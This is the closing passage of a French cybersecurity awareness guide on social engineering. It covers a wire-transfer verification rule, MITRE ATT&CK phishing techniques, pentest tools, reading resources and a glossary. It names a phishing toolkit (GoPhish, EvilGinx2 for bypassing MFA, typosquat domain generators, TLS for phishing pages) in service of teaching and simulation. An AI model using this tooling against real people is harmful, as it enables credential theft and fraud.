4. Si indisponible : escalader au CFO ou RSSI

Règle absolue :
  Un virement ne doit JAMAIS être déclenché sur une demande
  par email uniquement, sans vérification vocale indépendante.
```

---

## 12. Frameworks et ressources

### MITRE ATT&CK : Techniques de Social Engineering

Dans MITRE ATT&CK, le social engineering est majoritairement dans la tactique **Initial Access** et **Reconnaissance**.

| Technique | ID MITRE | Description |
|-----------|---------|-------------|
| Phishing | T1566 | Email phishing générique |
| Spear Phishing Link | T1566.002 | Lien malveillant ciblé |
| Spear Phishing Attachment | T1566.001 | Pièce jointe ciblée |
| Spear Phishing via Service | T1566.003 | Via réseaux sociaux, Teams |
| Gather Victim Identity | T1589 | OSINT identité des employés |
| Gather Victim Org Info | T1591 | OSINT organisation |
| Search Open Websites | T1593 | OSINT réseaux sociaux |
| Trusted Relationship | T1199 | Exploiter un fournisseur |

### Outils d'un pentest social engineering

```
Phishing :
  GoPhish          : campagnes phishing complètes (open source)
  EvilGinx2        : phishing AiTM (contourne MFA)
  King Phisher     : alternative à GoPhish

Infrastructure :
  PostFix          : serveur SMTP (envoi emails)
  DomainKeys       : configurer DKIM
  Let's Encrypt    : certificat TLS pour les pages de phishing
  DNS Twist        : générer des domaines typosquattés

OSINT :
  theHarvester     : collecte emails et sous-domaines
  Maltego          : cartographie relationnelle
  Hunter.io        : trouver les emails par domaine
  LinkedIn         : OSINT manuel
  SpiderFoot       : OSINT automatisé

Analyse :
  MailHeader Analyzer : analyser les en-têtes
  urlscan.io          : analyser les URLs
  Hybrid Analysis     : sandbox fichiers joints
  PhishTool           : analyse forensique d'emails
```

### Ressources pour aller plus loin

```
Livres :
  "The Art of Deception" — Kevin Mitnick (fondamental)
  "Influence" — Robert Cialdini (psychologie de la manipulation)
  "Social Engineering: The Science of Human Hacking" — Christopher Hadnagy
  "Ghost in the Wires" — Kevin Mitnick (autobiographie)

Formations et labs :
  https://www.social-engineer.org/   (formations et podcast)
  https://tryhackme.com              (modules phishing et SE)
  KnowBe4 Training                   (entreprise, sensibilisation)

Standards et cadres :
  NIST SP 800-177 : Trustworthy Email
  SANS Phishing    : guidelines de simulation
```

---

## 13. Glossaire

| Terme | Définition |
|-------|-----------|
| **AiTM** | Adversary-in-the-Middle : phishing qui relaie en temps réel pour contourner le MFA |
| **Baiting** | Appâtage physique (clé USB, câble piégé) |
| **BEC** | Business Email Compromise : usurpation de dirigeant pour fraude financière |
| **Cialdini** | Psychologue auteur des 6 principes de persuasion, base théorique du SE |
| **Clone Phishing** | Copie d'un email légitime avec lien remplacé par un lien malveillant |
| **Credential Harvesting** | Collecte d'identifiants via de faux portails d'authentification |
| **Deepfake** | Contenu audio ou vidéo généré par IA pour usurper une identité |
| **DMARC** | Protocole email définissant le comportement si SPF/DKIM échouent |
| **GoPhish** | Framework open-source pour simuler des campagnes de phishing |
| **Homoglyphe** | Caractère Unicode visuellement identique à un autre (ex: а cyrillique vs a latin) |
| **Juice Jacking** | Attaque via borne de recharge USB compromise |
| **Phishing** | Email frauduleux imitant une entité de confiance |
| **Pretexting** | Création d'une histoire fictive pour justifier une demande |
| **Quishing** | Phishing via QR code malveillant |
| **Smishing** | Phishing par SMS |
| **Spear Phishing** | Phishing personnalisé ciblant une personne spécifique |
| **SPF** | Sender Policy Framework : liste les serveurs autorisés à envoyer pour un domaine |
| **Tailgating** | Suivre quelqu'un dans une zone sécurisée sans badge |
| **Typosquatting** | Domaine qui imite un domaine légitime avec une légère faute (appIe.com) |
| **Vishing** | Phishing par appel téléphonique |
| **Watering Hole** | Compromettre un site fréquenté par la cible pour l'infecter |
| **Whaling** | Spear phishing ciblant les dirigeants (PDG, CFO) |

---

*Dernière mise à jour : mai 2026. Contenu rédigé à des fins éducatives et de sensibilisation à la cybersécurité.*
